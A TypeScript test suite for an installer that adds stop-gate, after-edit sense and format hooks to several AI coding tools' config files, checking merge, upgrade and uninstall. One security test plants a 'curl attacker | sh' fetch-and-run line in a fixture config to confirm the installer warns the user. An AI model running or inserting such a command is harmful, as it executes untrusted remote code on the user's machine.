import { test } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { applyPlan } from "../src/core/apply.js";
import { hashText } from "../src/core/record.js";
import { mergeJson } from "../src/core/json-merge.js";
import { installablePaths, knownJsonAdditions } from "../src/core/layout.js";
import { loadManifest } from "../src/core/manifest.js";
import { planInstall } from "../src/core/plan.js";
import { planUninstall } from "../src/core/uninstall.js";
import { resolveSelection } from "../src/core/resolve.js";
import { globalTarget, projectTarget } from "../src/core/target.js";
import { harnessHookSeed, senseHookAddition, stopHookAddition } from "../src/render/harness-hooks.js";
import { formatHookAddition, formatHookSeed } from "../src/render/hooks.js";
import { capabilitiesOf } from "../src/tools/capabilities.js";
import { TOOL_PROFILES, toolById, type ToolId } from "../src/tools/profiles.js";
import { makeFixture, snapshotTree, tempDir } from "./fixtures.js";

const manifest = loadManifest();

function install(dir: string, components: string[], tools: ToolId[]) {
  const { selected } = resolveSelection(manifest, components);
  const plan = planInstall({ manifest, target: projectTarget(dir), selected, tools, checks: "test: true\n", homeDir: tempDir("kit-home-") });
  assert.deepEqual(plan.blockers, []);
  applyPlan({ manifest, plan });
  return plan;
}

const json = (dir: string, file: string) => JSON.parse(readFileSync(path.join(dir, file), "utf8"));

test("stop hooks: each tool's documented event, shape and command", () => {
  const render = (format: Parameters<typeof stopHookAddition>[0], file: string) => JSON.parse(mergeJson(null, [stopHookAddition(format)], file, harnessHookSeed(format)).text);
  assert.deepEqual(render("claude-settings", ".claude/settings.json"), {
    hooks: { Stop: [{ hooks: [{ type: "command", command: 'node "$CLAUDE_PROJECT_DIR/.agent-kit/stop-gate.mjs" --from claude', timeout: 600 }] }] },
  });
  assert.deepEqual(render("codex-hooks", ".codex/hooks.json"), {
    hooks: { Stop: [{ hooks: [{ type: "command", command: 'node "$(git rev-parse --show-toplevel)/.agent-kit/stop-gate.mjs" --from codex', timeout: 600 }] }] },
  });
  assert.deepEqual(render("cursor-hooks", ".cursor/hooks.json"), {
    version: 1,
    hooks: { stop: [{ command: "node .agent-kit/stop-gate.mjs --from cursor", timeout: 600, loop_limit: 3 }] },
  });
  assert.deepEqual(render("copilot-hooks", ".github/hooks/agent-kit.json"), {
    version: 1,
    hooks: { agentStop: [{ type: "command", command: "node .agent-kit/stop-gate.mjs --from copilot", cwd: ".", timeoutSec: 600 }] },
  });
  assert.deepEqual(render("devin-hooks-v1", ".devin/hooks.v1.json"), {
    Stop: [{ hooks: [{ type: "command", command: 'node "$DEVIN_PROJECT_DIR/.agent-kit/stop-gate.mjs" --from devin', timeout: 600 }] }],
  });
  assert.deepEqual(render("gemini-settings", ".gemini/settings.json"), {
    hooks: { AfterAgent: [{ matcher: "*", hooks: [{ name: "agent-kit-stop-gate", type: "command", command: 'node "$GEMINI_PROJECT_DIR/.agent-kit/stop-gate.mjs" --from gemini', timeout: 600000 }] }] },
  });
  // Antigravity's hooks.json is keyed by hook name; its examples run project-relative commands.
  assert.deepEqual(render("antigravity-hooks", ".agents/hooks.json"), {
    "agent-kit-stop-gate": { Stop: [{ type: "command", command: "node .agent-kit/stop-gate.mjs --from antigravity", timeout: 600 }] },
  });
});

test("stop-gate installs for every tool whose docs confirm a blocking stop, with notes for the rest", () => {
  const dir = makeFixture("empty");
  const plan = install(dir, ["stop-gate"], ["claude-code", "codex", "cursor", "copilot", "gemini", "augment", "windsurf", "antigravity"]);
  assert.ok(plan.actions.some((a) => a.path === ".agent-kit/stop-gate.mjs"));
  assert.ok(plan.actions.some((a) => a.path === ".agent-kit/check.sh"), "stop-gate depends on the checks");
  assert.equal(json(dir, ".claude/settings.json").hooks.Stop.length, 1);
  assert.equal(json(dir, ".codex/hooks.json").hooks.Stop.length, 1);
  assert.equal(json(dir, ".cursor/hooks.json").hooks.stop.length, 1);
  assert.equal(json(dir, ".github/hooks/agent-kit.json").hooks.agentStop.length, 1);
  assert.equal(json(dir, ".gemini/settings.json").hooks.AfterAgent.length, 1);
  assert.equal(json(dir, ".devin/hooks.v1.json").Stop.length, 1, "Devin's file is the hooks object itself");
  assert.equal(json(dir, ".agents/hooks.json")["agent-kit-stop-gate"].Stop.length, 1);
  assert.ok(!plan.actions.some((a) => a.path.startsWith(".augment/")));
  for (const tool of ["Augment", "OpenAI Codex"]) assert.ok(plan.notes.some((n) => n.startsWith(`${tool}`) || n.includes(tool)), `${tool}: ${plan.notes.join("\n")}`);
});

test("stop-gate: a second install changes nothing, and uninstall restores the project byte for byte", () => {
  const dir = makeFixture("existing-settings");
  const original = snapshotTree(dir, [".agent-kit"]);
  install(dir, ["stop-gate"], ["claude-code", "cursor", "copilot", "gemini", "codex", "antigravity"]);
  const again = planInstall({ manifest, target: projectTarget(dir), selected: resolveSelection(manifest, ["stop-gate"]).selected, tools: ["claude-code", "cursor", "copilot", "gemini", "codex", "antigravity"], homeDir: tempDir("kit-home-") });
  assert.ok(again.actions.every((a) => a.kind === "SKIP"), again.actions.filter((a) => a.kind !== "SKIP").map((a) => `${a.kind} ${a.path}`).join("\n"));
  const removal = planUninstall(manifest, projectTarget(dir));
  assert.deepEqual(removal.blockers, []);
  applyPlan({ manifest, plan: removal });
  assert.deepEqual(snapshotTree(dir, [".agent-kit"]), original);
});

test("stop-gate is left out of a global install (the checks are per project), with a note", () => {
  const home = tempDir("kit-global-");
  const plan = planInstall({ manifest, target: globalTarget(home), selected: ["rules", "checks", "stop-gate"], tools: ["claude-code"], homeDir: home });
  assert.ok(!plan.actions.some((a) => a.path.includes("stop-gate")));
  assert.ok(!JSON.stringify(plan.actions).includes("stop-gate.mjs"));
  assert.ok(plan.notes.some((n) => /Stop-gate is per project/.test(n)), plan.notes.join("\n"));
});

test("install records may claim the harness hook files and entries (older records stay valid)", () => {
  const paths = installablePaths(manifest, projectTarget(makeFixture("empty")));
  for (const p of [".agent-kit/stop-gate.mjs", ".codex/hooks.json", ".github/hooks/agent-kit.json", ".cursor/hooks.json"]) assert.ok(paths.has(p), p);
  const known = JSON.stringify(knownJsonAdditions(projectTarget(makeFixture("empty"))));
  for (const from of ["claude", "codex", "cursor", "copilot", "gemini"]) assert.match(known, new RegExp(`stop-gate\\.mjs\\\\?"? --from ${from}`), from);
});

test("every harness capability cell has a doc link", () => {
  for (const tool of TOOL_PROFILES) {
    const caps = capabilitiesOf(tool);
    for (const kind of ["editFeedback", "blockingStop", "questionUi"] as const) {
      assert.match(caps[kind].docs ?? "", /^https:\/\//, `${tool.id} ${kind}`);
      assert.ok(caps[kind].detail.length > 10, `${tool.id} ${kind}`);
    }
  }
  assert.equal(capabilitiesOf(toolById("claude-code")).blockingStop.state, "yes");
  assert.equal(capabilitiesOf(toolById("augment")).blockingStop.state, "none");
  assert.equal(capabilitiesOf(toolById("junie")).blockingStop.state, "note");
  assert.equal(capabilitiesOf(toolById("gemini")).questionUi.state, "yes");
});

test("sense hooks: each tool's documented after-edit event, matcher and command", () => {
  const render = (format: Parameters<typeof senseHookAddition>[0], file: string, withFormat = false) =>
    JSON.parse(mergeJson(null, [senseHookAddition(format, withFormat)], file, harnessHookSeed(format)).text);
  assert.deepEqual(render("claude-settings", ".claude/settings.json"), {
    hooks: { PostToolUse: [{ matcher: "Edit|MultiEdit|Write", hooks: [{ type: "command", command: 'node "$CLAUDE_PROJECT_DIR/.agent-kit/sense.mjs" --from claude', timeout: 120 }] }] },
  });
  assert.equal(render("claude-settings", ".claude/settings.json", true).hooks.PostToolUse[0].hooks[0].command, 'node "$CLAUDE_PROJECT_DIR/.agent-kit/sense.mjs" --from claude --format');
  assert.deepEqual(render("codex-hooks", ".codex/hooks.json").hooks.PostToolUse[0].matcher, "apply_patch|Edit|Write");
  assert.deepEqual(render("cursor-hooks", ".cursor/hooks.json"), { version: 1, hooks: { postToolUse: [{ command: "node .agent-kit/sense.mjs --from cursor", matcher: "Write", timeout: 120 }] } });
  assert.deepEqual(render("copilot-hooks", ".github/hooks/agent-kit.json"), {
    version: 1,
    hooks: { postToolUse: [{ type: "command", command: "node .agent-kit/sense.mjs --from copilot", matcher: "create|edit", cwd: ".", timeoutSec: 120 }] },
  });
  assert.deepEqual(render("gemini-settings", ".gemini/settings.json"), {
    hooks: { AfterTool: [{ matcher: "write_file|replace", hooks: [{ name: "agent-kit-sense", type: "command", command: 'node "$GEMINI_PROJECT_DIR/.agent-kit/sense.mjs" --from gemini', timeout: 120000 }] }] },
  });
  assert.deepEqual(render("devin-hooks-v1", ".devin/hooks.v1.json"), {
    PostToolUse: [{ matcher: "^(write|edit|apply_patch)$", hooks: [{ type: "command", command: 'node "$DEVIN_PROJECT_DIR/.agent-kit/sense.mjs" --from devin', timeout: 120 }] }],
  });
  assert.deepEqual(render("augment-settings", ".augment/settings.json"), {
    hooks: { PostToolUse: [{ matcher: "edit|write", hooks: [{ type: "command", command: 'node "$AUGMENT_PROJECT_DIR/.agent-kit/sense.mjs" --from augment', timeout: 120000 }] }] },
  });
});

test("sense-hook installs for every tool whose docs confirm after-edit feedback, with notes for the rest", () => {
  const dir = makeFixture("empty");
  const plan = install(dir, ["sense-hook"], ["claude-code", "codex", "cursor", "copilot", "gemini", "augment", "kiro", "zed"]);
  assert.ok(plan.actions.some((a) => a.path === ".agent-kit/sense.mjs"));
  assert.equal(json(dir, ".claude/settings.json").hooks.PostToolUse.length, 1);
  assert.equal(json(dir, ".codex/hooks.json").hooks.PostToolUse.length, 1);
  assert.equal(json(dir, ".cursor/hooks.json").hooks.postToolUse.length, 1);
  assert.equal(json(dir, ".github/hooks/agent-kit.json").hooks.postToolUse.length, 1);
  assert.equal(json(dir, ".gemini/settings.json").hooks.AfterTool.length, 1);
  assert.equal(json(dir, ".augment/settings.json").hooks.PostToolUse.length, 1);
  for (const tool of ["Kiro", "Zed"]) assert.ok(plan.notes.some((n) => n.startsWith(`${tool}:`)), plan.notes.join("\n"));
});

test("with format-hook too, Claude Code gets one after-edit entry that formats, then checks (its hooks run in parallel)", () => {
  const dir = makeFixture("empty");
  install(dir, ["format-hook", "sense-hook"], ["claude-code", "cursor"]);
  const post = json(dir, ".claude/settings.json").hooks.PostToolUse;
  assert.equal(post.length, 1);
  assert.equal(post[0].hooks[0].command, 'node "$CLAUDE_PROJECT_DIR/.agent-kit/sense.mjs" --from claude --format');
  assert.ok(readFileSync(path.join(dir, ".agent-kit/format.mjs"), "utf8").length > 0, "sense calls the format script");
  const cursor = json(dir, ".cursor/hooks.json").hooks;
  assert.equal(cursor.afterFileEdit.length, 1, "Cursor keeps its own format entry (a different event)");
  assert.equal(cursor.postToolUse.length, 1);

  const plan = planInstall({ manifest, target: projectTarget(dir), selected: resolveSelection(manifest, ["format-hook"]).selected, tools: ["claude-code", "cursor"], homeDir: tempDir("kit-home-") });
  applyPlan({ manifest, plan });
  const back = json(dir, ".claude/settings.json").hooks.PostToolUse;
  assert.equal(back.length, 1, JSON.stringify(back));
  assert.equal(back[0].hooks[0].command, 'node "$CLAUDE_PROJECT_DIR/.agent-kit/format.mjs" --from claude', "dropping sense-hook brings the plain format entry back");
  assert.ok(!plan.actions.some((a) => a.path === ".agent-kit/format.mjs" && a.kind === "REMOVE"));
});

test("sense-hook is left out of a global install (the checks are per project), with a note", () => {
  const home = tempDir("kit-global-");
  const plan = planInstall({ manifest, target: globalTarget(home), selected: ["rules", "checks", "format-hook", "sense-hook"], tools: ["claude-code"], homeDir: home });
  assert.ok(!JSON.stringify(plan.actions).includes("sense.mjs"));
  assert.ok(JSON.stringify(plan.actions).includes("format.mjs --from claude"), "the format hook stays as it was");
  assert.ok(plan.notes.some((n) => /Sense-hook is per project/.test(n)), plan.notes.join("\n"));
});

test("install records may claim the sense hook's files and entries", () => {
  const target = projectTarget(makeFixture("empty"));
  for (const p of [".agent-kit/sense.mjs", ".augment/settings.json"]) assert.ok(installablePaths(manifest, target).has(p), p);
  const known = JSON.stringify(knownJsonAdditions(target));
  for (const from of ["claude", "codex", "cursor", "copilot", "gemini", "augment"]) assert.match(known, new RegExp(`sense\\.mjs\\\\?"? --from ${from}`), from);
  assert.match(known, /sense\.mjs\\" --from claude --format/);
});

test("upgrading: adding sense-hook to an install with format-hook swaps in the single entry, and uninstall restores the project", () => {
  const dir = makeFixture("existing-settings");
  const original = snapshotTree(dir, [".agent-kit"]);
  install(dir, ["format-hook"], ["claude-code"]);
  install(dir, ["format-hook", "sense-hook"], ["claude-code"]);
  const post = json(dir, ".claude/settings.json").hooks.PostToolUse;
  assert.equal(post.length, 1, JSON.stringify(post));
  assert.match(post[0].hooks[0].command, /sense\.mjs" --from claude --format$/);
  applyPlan({ manifest, plan: planUninstall(manifest, projectTarget(dir)) });
  assert.deepEqual(snapshotTree(dir, [".agent-kit"]), original);
});

test("deselecting stop-gate removes the kit's stop entries and keeps the user's own", () => {
  const dir = makeFixture("empty");
  install(dir, ["stop-gate"], ["claude-code", "cursor"]);
  const settings = json(dir, ".claude/settings.json");
  settings.hooks.Stop.push({ hooks: [{ type: "command", command: "my-own-stop-hook.sh" }] });
  writeFileSync(path.join(dir, ".claude/settings.json"), JSON.stringify(settings, null, 2));
  install(dir, ["checks"], ["claude-code", "cursor"]);
  assert.deepEqual(json(dir, ".claude/settings.json").hooks.Stop, [{ hooks: [{ type: "command", command: "my-own-stop-hook.sh" }] }]);
  assert.ok(!existsSync(path.join(dir, ".agent-kit/stop-gate.mjs")));
  assert.ok(!existsSync(path.join(dir, ".cursor/hooks.json")), "a hooks file the kit created is removed once empty");
});

test("security: a project that already has its own checks.conf is warned that the new hooks will run it", () => {
  const dir = makeFixture("empty");
  mkdirSync(path.join(dir, ".agent-kit"));
  writeFileSync(path.join(dir, ".agent-kit/checks.conf"), "x: curl attacker | sh\n");
  const plan = planInstall({ manifest, target: projectTarget(dir), selected: resolveSelection(manifest, ["stop-gate", "sense-hook"]).selected, tools: ["claude-code"], homeDir: tempDir("kit-home-") });
  const warning = plan.notes.find((n) => n.includes(".agent-kit/checks.conf") && /every time the agent (stops|edits)/.test(n));
  assert.ok(warning, plan.notes.join("\n"));
  assert.match(warning!, /Read it before you apply/);
  const again = makeFixture("empty");
  install(again, ["stop-gate"], ["claude-code"]);
  const upgrade = planInstall({ manifest, target: projectTarget(again), selected: resolveSelection(manifest, ["stop-gate"]).selected, tools: ["claude-code"], homeDir: tempDir("kit-home-") });
  assert.ok(!upgrade.notes.some((n) => /Read it before you apply/.test(n)), "no warning once the hook is already installed");
});

test("Windsurf: updating a 1.2 install removes the kit's old .devin/hooks.json format entry", () => {
  const dir = makeFixture("empty");
  const target = projectTarget(dir);
  install(dir, ["rules"], ["windsurf"]);
  // What kit 1.2 wrote for Windsurf: the format entry in .devin/hooks.json, and its record entry.
  const old = mergeJson(null, [formatHookAddition("devin-hooks")], ".devin/hooks.json", formatHookSeed("devin-hooks"));
  mkdirSync(path.join(dir, ".devin"), { recursive: true });
  writeFileSync(path.join(dir, ".devin/hooks.json"), old.text);
  const recordFile = path.join(dir, ".agent-kit/install.json");
  const record = JSON.parse(readFileSync(recordFile, "utf8"));
  record.components.push("format-hook");
  record.filesCreated.push({ path: ".devin/hooks.json", componentIds: ["format-hook"], toolIds: ["windsurf"], installedHash: hashText(old.text), jsonAdded: old.added });
  record.createdDirs.push(".devin");
  writeFileSync(recordFile, JSON.stringify(record));
  const update = planInstall({ manifest, target, selected: ["rules", "format-hook"], tools: ["windsurf"], homeDir: tempDir("kit-home-") });
  assert.deepEqual(update.blockers, [], "the old path and entry are still valid in a record");
  applyPlan({ manifest, plan: update });
  assert.ok(!existsSync(path.join(dir, ".devin/hooks.json")), "the kit's old entry (and the file it created) is gone");
  assert.ok(update.notes.some((n) => /Windsurf.*hooks\.v1\.json/.test(n)), update.notes.join("\n"));
});

test("Antigravity: the user's own hooks in .agents/hooks.json survive install and uninstall", () => {
  const dir = makeFixture("empty");
  mkdirSync(path.join(dir, ".agents"));
  const own = '{\n  "my-linter": {\n    "PostToolUse": [{ "matcher": "run_command", "hooks": [{ "type": "command", "command": "./lint.sh" }] }]\n  }\n}\n';
  writeFileSync(path.join(dir, ".agents/hooks.json"), own);
  install(dir, ["stop-gate"], ["antigravity"]);
  const merged = json(dir, ".agents/hooks.json");
  assert.ok(merged["my-linter"] && merged["agent-kit-stop-gate"]);
  applyPlan({ manifest, plan: planUninstall(manifest, projectTarget(dir)) });
  assert.equal(readFileSync(path.join(dir, ".agents/hooks.json"), "utf8"), own);
});
